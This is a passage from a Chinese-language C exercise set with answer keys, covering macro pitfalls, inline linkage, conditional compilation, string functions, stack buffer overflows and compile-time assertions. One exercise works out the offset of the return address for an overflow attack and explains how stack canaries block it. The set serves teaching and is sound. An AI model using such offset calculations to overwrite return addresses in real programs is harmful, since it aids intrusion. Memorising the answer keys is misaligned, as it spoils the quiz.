   > **參考答案**（核心關鍵＋詳細說明）
   >
   > **2-1**【[第二節〈陷阱 ③〉](../html/c/前處理器與安全的C-巨集陷阱、typeof、條件編譯、static-inline、字串函式與緩衝區溢位.html#陷阱-③好幾個敘述的巨集碰到沒加大括號的-if)】
   >
   > **核心關鍵**：
   >
   > 1. 只印 `count = 1`。
   >
   > **詳細說明**：展開成 `if (argc > 1) puts("got args"); count++;`，`if` 只管 `puts`，`count++` 一定執行。`-Wall` 會給 `-Wmultistatement-macros` 警告。
   >
   > **2-2**【同上〈只加大括號也不行〉】
   >
   > **核心關鍵**：
   >
   > 1. 編譯失敗，錯在 `else` 那一行：`‘else’ without a previous ‘if’`（`else` 前面沒有 `if`）。
   >
   > **詳細說明**：展開成 `{ … };`，`;` 是一個空敘述，`if` 在 `{ … }` 結束時就結束了。
   >
   > **2-3**【同上〈`do { … } while (0)`〉】
   >
   > **核心關鍵**：
   >
   > 1. `#define LOG_AND_COUNT(msg)	do { puts(msg); count++; } while (0)`。

3. 標頭檔裡的函式。`util.h` 被 `x.c`、`y.c` 兩個檔案 `#include`，兩個檔案都呼叫 `twice(3)`，用 `gcc -O0 x.c y.c -o app` 編譯連結。`util.h` 裡 `twice` 的定義分別寫成下面三種：
   ```c
   /* A */ int twice(int v) { return v * 2; }
   /* B */ inline int twice(int v) { return v * 2; }
   /* C */ static inline int twice(int v) { return v * 2; }
   ```
   (1) 【預測題】A、B、C 各是：成功，還是失敗？失敗的寫出是編譯還是連結失敗，以及錯誤的關鍵字（例如 `multiple definition`、`undefined reference`）。(2) 【預測題】B 改成用 `-O2` 編譯，結果會變嗎？(3) 【回想題】C 用 `-O0` 編譯後，`nm x.o | grep twice` 印出什麼類型字母？決定「兩個 `.o` 都有 `twice` 卻不會撞名」的是哪一件事？寫一句。

   > 3-3 用的 `nm` 類型字母對照表（完整的見[〈實用 C 工具〉第六節](../html/c/實用C工具-常查的表放在同一頁.html#六nm-的符號類型字母tdbru全部-19-個)）：`T`／`t` 程式碼區（大寫全域、小寫 `static`）、`D`／`d` 已初始化資料、`B`／`b` 未初始化資料、`U` 未定義、`W`／`w` 弱符號。

   > **參考答案**（核心關鍵＋詳細說明）
   >
   > **3-1**【[第六節〈實驗：同一個函式，三種寫法放進標頭檔〉](../html/c/前處理器與安全的C-巨集陷阱、typeof、條件編譯、static-inline、字串函式與緩衝區溢位.html#實驗同一個函式三種寫法放進標頭檔)】
   >
   > **核心關鍵**：
   >
   > 1. A：連結失敗，`multiple definition of 'twice'`。
   > 2. B：連結失敗，`undefined reference to 'twice'`。
   > 3. C：成功。
   >
   > **3-2**【同上〈② 只加 `inline`〉】
   >
   > **核心關鍵**：
   >
   > 1. 會變：`-O2` 時兩個呼叫都被展開，不需要那份函式，連結成功。
   >
   > **詳細說明**：所以 B 的寫法是「能不能編過看最佳化等級」，最糟的那種錯。
   >
   > **3-3**【同上〈③ `static inline`〉】
   >
   > **核心關鍵**：
   >
   > 1. `t`（小寫）；`static` 讓每個 `.o` 的 `twice` 都是 `LOCAL` 符號，連結器不拿它去跟別的檔案比對名字。
   >
   > **詳細說明**：`-O2` 時兩個 `.o` 都不會有 `twice`（都展開了）。

4. 條件編譯。用第五節的 `kconfig.h`（`IS_ENABLED` 從 kernel 摘出的那幾行），`net.c` 如下：
   ```c
   #include <stdio.h>
   #include "kconfig.h"

   int main(void)
   {
   #ifdef CONFIG_DEBUG
   	puts("A");
   #endif
   #if defined(CONFIG_DEBUG) || defined(CONFIG_DEBUG_MODULE)
   	puts("B");
   #endif
   	if (IS_ENABLED(CONFIG_DEBUG))
   		puts("C");
   	if (IS_BUILTIN(CONFIG_DEBUG))
   		puts("D");
   	return 0;
   }
   ```
   (1) 【預測題】分別用 `gcc net.c`、`gcc -DCONFIG_DEBUG=1 net.c`、`gcc -DCONFIG_DEBUG_MODULE=1 net.c` 編譯執行，各印出哪幾個字母？(2) 【預測題】把 `puts("A");` 和 `puts("C");` 都打錯成 `put("A");`、`put("C");`，用 `gcc -Wall net.c`（不定義任何 `CONFIG_`）編譯，哪一行會出現 `implicit declaration of function ‘put’`？(3) 【回想題】kernel 建議用 `if (IS_ENABLED(...))` 代替 `#ifdef`，決定它比較好的是哪一件事？寫一句。

   > **參考答案**（核心關鍵＋詳細說明）
   >
   > **4-1**【[第五節〈實驗：同一個開關，兩種寫法〉](../html/c/前處理器與安全的C-巨集陷阱、typeof、條件編譯、static-inline、字串函式與緩衝區溢位.html#實驗同一個開關兩種寫法)】
   >
   > **核心關鍵**：
   >
   > 1. 沒定義：什麼都不印。
   > 2. `CONFIG_DEBUG=1`：`A`、`B`、`C`、`D`。
   > 3. `CONFIG_DEBUG_MODULE=1`：`B`、`C`。
   >
   > **詳細說明**：`IS_BUILTIN` 只看 `CONFIG_DEBUG`（選 `y`），`IS_ENABLED` 是 `y` 或 `m` 都算。`#ifdef CONFIG_DEBUG` 不認 `_MODULE`。
   >
   > **4-2**【[第五節〈為什麼 kernel 偏好 `if (IS_ENABLED(...))`〉](../html/c/前處理器與安全的C-巨集陷阱、typeof、條件編譯、static-inline、字串函式與緩衝區溢位.html#為什麼-kernel-偏好-if-is_enabled)】
   >
   > **核心關鍵**：
   >
   > 1. 只有 `put("C");` 那一行。
   >
   > **詳細說明**：`#ifdef` 沒成立的那段被前處理器刪掉，編譯器看不到；`IS_ENABLED` 那段變成 `if (0)`，還是會被編譯、檢查。
   >
   > **4-3**【同上】
   >
   > **核心關鍵**：
   >
   > 1. `if (0)` 裡的程式碼還是會被編譯器檢查（只是最佳化時刪掉），所以每種設定下都檢查得到全部的程式碼；`#ifdef` 沒選到的那段根本沒被編譯。

5. 字串函式。
   ```c
   #include <stdio.h>
   #include <string.h>

   int main(void)
   {
   	char a[6], b[6], c[6];
   	int n;
   	size_t m;

   	memset(a, 'X', sizeof(a));
   	strncpy(a, "abc", sizeof(a));
   	memset(b, 'X', sizeof(b));
   	strncpy(b, "abcdef", sizeof(b));
   	n = snprintf(c, sizeof(c), "%d", 1234567);
   	m = strlcpy(c, "hello", sizeof(c));
   	printf("%d %zu\n", n, m);
   	return 0;
   }
   ```
   (1) 【預測題】`strncpy` 之後，`a` 的 6 個 byte、`b` 的 6 個 byte 各是什麼（用字元或 `00` 寫，例如 `a b c 00 …`）？(2) 【預測題】`printf` 印出什麼？`snprintf` 之後（`strlcpy` 之前）`c` 是什麼字串？(3) 【預測題】對或錯：「`strlcpy` 回傳的值小於 `sizeof(c)`，就表示沒有截斷。」錯的話給一個反例。

   > **參考答案**（核心關鍵＋詳細說明）
   >
   > **5-1**【[第七節〈實驗：`strncpy` 的兩個怪行為〉](../html/c/前處理器與安全的C-巨集陷阱、typeof、條件編譯、static-inline、字串函式與緩衝區溢位.html#實驗strncpy-的兩個怪行為)】
   >
   > **核心關鍵**：
   >
   > 1. `a`：`a b c 00 00 00`。
   > 2. `b`：`a b c d e f`（沒有 `00`）。
   >
   > **5-2**【[第七節〈實驗：`snprintf` 與 `strlcpy` 的回傳值能抓到截斷〉](../html/c/前處理器與安全的C-巨集陷阱、typeof、條件編譯、static-inline、字串函式與緩衝區溢位.html#實驗snprintf-與-strlcpy-的回傳值能抓到截斷)】
   >
   > **核心關鍵**：
   >
   > 1. 印 `7 5`。
   > 2. `c` 是 `"12345"`。
   >
   > **詳細說明**：`1234567` 要 7 個字，`c` 6 byte 放 5 個字加 `'\0'`；回傳「本來要寫幾個」＝ 7。`"hello"` 5 個字剛好放得下，回傳 `strlen("hello")` ＝ 5。
   >
   > **5-3**【同上】
   >
   > **核心關鍵**：
   >
   > 1. 對。
   >
   > **詳細說明**：回傳的是 `strlen(src)`。小於 `size` 表示整個 `src` 加 `'\0'` 都放得下，沒有截斷；≥ `size` 才是截斷了。（注意不是「≤」：回傳 6、`size` 6 時只放了 5 個字，是截斷。）

6. 緩衝區溢位。某個程式的函式 `parse` 用 `-O0 -fno-stack-protector -no-pie` 編譯，開頭是：
   ```asm
   parse:
   	endbr64
   	push   %rbp                 # 推舊的 %rbp
   	mov    %rsp,%rbp
   	sub    $0x40,%rsp
   	lea    -0x30(%rbp),%rax     # buf 的位址
   	mov    $0x100,%edx          # 最多讀 0x100 byte
   	mov    %rax,%rsi
   	mov    $0x0,%edi
   	call   read@plt
   ```
   (1) 【預測題】輸入從 `buf[0]` 開始寫，第幾個 byte 到第幾個 byte（從 0 算）會落在返回位址上？(2) 【預測題】同一個程式改成 Ubuntu 預設選項重編（canary、PIE 都開），用 (1) 算出的攻擊輸入執行，程式在哪一個時間點、印出什麼訊息結束（寫出訊息的意思即可）？(3) 【回想題】canary 擋得住「蓋返回位址」，決定它擋得住的是哪一件事？寫一句。

   > **參考答案**（核心關鍵＋詳細說明）
   >
   > **6-1**【[第八節〈堆疊上，陣列的「後面」是返回位址〉](../html/c/前處理器與安全的C-巨集陷阱、typeof、條件編譯、static-inline、字串函式與緩衝區溢位.html#堆疊上陣列的後面是返回位址)】
   >
   > **核心關鍵**：
   >
   > 1. 第 56～63 byte。
   >
   > **詳細說明**：`buf` 在 `%rbp - 0x30`，到 `%rbp` 是 0x30 ＝ 48 byte（第 0～47）；舊 `%rbp` 佔第 48～55；返回位址在 `%rbp + 8`，第 56～63。
   >
   > **6-2**【[第八節〈防線一：canary〉](../html/c/前處理器與安全的C-巨集陷阱、typeof、條件編譯、static-inline、字串函式與緩衝區溢位.html#防線一canary堆疊保護)】
   >
   > **核心關鍵**：
   >
   > 1. `parse` 要 `ret` 之前，檢查 canary 發現被改了，印 `*** stack smashing detected ***`，`abort()` 結束（狀態 134）。
   >
   > **詳細說明**：PIE 讓攻擊輸入裡寫死的位址也不對，但程式還沒走到 `ret` 就被 canary 擋下了。重編之後版面也會變（canary 佔掉 `%rbp - 8`），但從 `buf` 往上寫到返回位址一定會先經過 canary。
   >
   > **6-3**【同上】
   >
   > **核心關鍵**：
   >
   > 1. canary 放在返回位址的**下面**（`buf` 和返回位址之間），陣列往上寫要蓋到返回位址就一定先改到它，而它的值是每個行程隨機的，攻擊者寫不回原樣。

7. 編譯期的型別檢查。7-1 用的程式 `pairs.c`：
   ```c
   #include <stdio.h>

   #define __same_type(a, b) __builtin_types_compatible_p(typeof(a), typeof(b))

   int main(void)
   {
   	int a[3];
   	int *p = a;
   	const char *s = "x";
   	char *t = NULL;
   	volatile int v = 0;
   	int i = 0;
   	char c = 0;
   	signed char sc = 0;

   	printf("%d%d%d%d\n", __same_type(a, p), __same_type(s, t),
   	       __same_type(v, i), __same_type(c, sc));
   	return 0;
   }
   ```
   7-2、7-3 用的程式 `gm2.c`（照第四節 `genmask.c` 的簡化版 `GENMASK`；`-DSWAP` 會打開 `GENMASK(2, 5)` 那一行）：
   ```c
   #include <stdio.h>

   #define BUILD_BUG_ON_ZERO(e) \
   	((int)sizeof(struct { _Static_assert(!(e), #e " is true"); }))

   #define GENMASK(h, l)							\
   	((unsigned long)(BUILD_BUG_ON_ZERO((l) > (h)) +			\
   			 (~0UL << (l) & ~0UL >> (64 - 1 - (h)))))

   int main(void)
   {
   	printf("%#lx %#lx\n", GENMASK(15, 8), GENMASK(3, 3));
   #ifdef SWAP
   	printf("%#lx\n", GENMASK(2, 5));
   #endif
   	return 0;
   }
   ```
   (1) 【預測題】`pairs.c` 印出哪 4 個數字？(2) 【預測題】`gcc gm2.c && ./a.out` 印出什麼？`gcc -DSWAP gm2.c` 的結果是什麼（成功，或失敗的訊息意思）？(3) 【回想題】`_Static_assert` 本身不能寫在運算式裡，`BUILD_BUG_ON_ZERO` 能放進 `GENMASK` 的加法裡，決定它能放進去的是哪一件事？寫一句。

   > **參考答案**（核心關鍵＋詳細說明）
   >
   > **7-1**【[第四節〈`__same_type`：兩個型別一不一樣〉](../html/c/前處理器與安全的C-巨集陷阱、typeof、條件編譯、static-inline、字串函式與緩衝區溢位.html#__same_type兩個型別一不一樣)】
   >
   > **核心關鍵**（答到這幾點就算對）：
   >
   > 1. `0010`。
   >
   > **詳細說明**：`int[3]` 和 `int *` 不同（`typeof` 不讓陣列退化成指標）→ 0；`const char *` 和 `char *` 不同：`const` 在指標**指向的**型別上，不是最外層，所以不能忽略 → 0；`volatile int` 和 `int` 只差最外層的 `volatile`，忽略 → 1；`char` 和 `signed char` 是兩個不同的型別 → 0。本機實測印 `0010`。
   >
   > **7-2**【[第四節〈在運算式裡讓編譯失敗：`BUILD_BUG_ON_ZERO` 與 `GENMASK`〉](../html/c/前處理器與安全的C-巨集陷阱、typeof、條件編譯、static-inline、字串函式與緩衝區溢位.html#在運算式裡讓編譯失敗build_bug_on_zero-與-genmask)】
   >
   > **核心關鍵**：
   >
   > 1. 印 `0xff00 0x8`。
   > 2. `-DSWAP` 編譯失敗：static assertion failed，訊息是 `"(5) > (2) is true"`（參數順序寫反，`l > h`）。
   >
   > **詳細說明**：`GENMASK(15, 8)` 是第 8～15 位全是 1，`0xff00`；`GENMASK(3, 3)` 只有第 3 位，`0x8`。`GENMASK(2, 5)` 的 `l`（5）比 `h`（2）大，`BUILD_BUG_ON_ZERO((5) > (2))` 裡的 `_Static_assert(!(…))` 不成立，訊息是 `#e " is true"` 把條件原文變成字串。
   >
   > **7-3**【同上】
   >
   > **核心關鍵**：
   >
   > 1. 把 `_Static_assert` 包進一個沒有欄位的 `struct`，再取 `sizeof`：`sizeof(…)` 是運算式，空的 `struct` 大小是 0，所以條件成立時編譯失敗、不成立時整個是值為 0 的 `int`。
   >
   > **詳細說明**：`_Static_assert` 是宣告，只能出現在能寫宣告的地方，`struct` 的大括號裡是其中一個。空的 `struct` 是 GNU 擴充（`-pedantic` 會警告 `struct has no members`）。前面的 `(int)` 把 `sizeof` 的 `size_t` 轉成 `int`，加進去不改變結果。

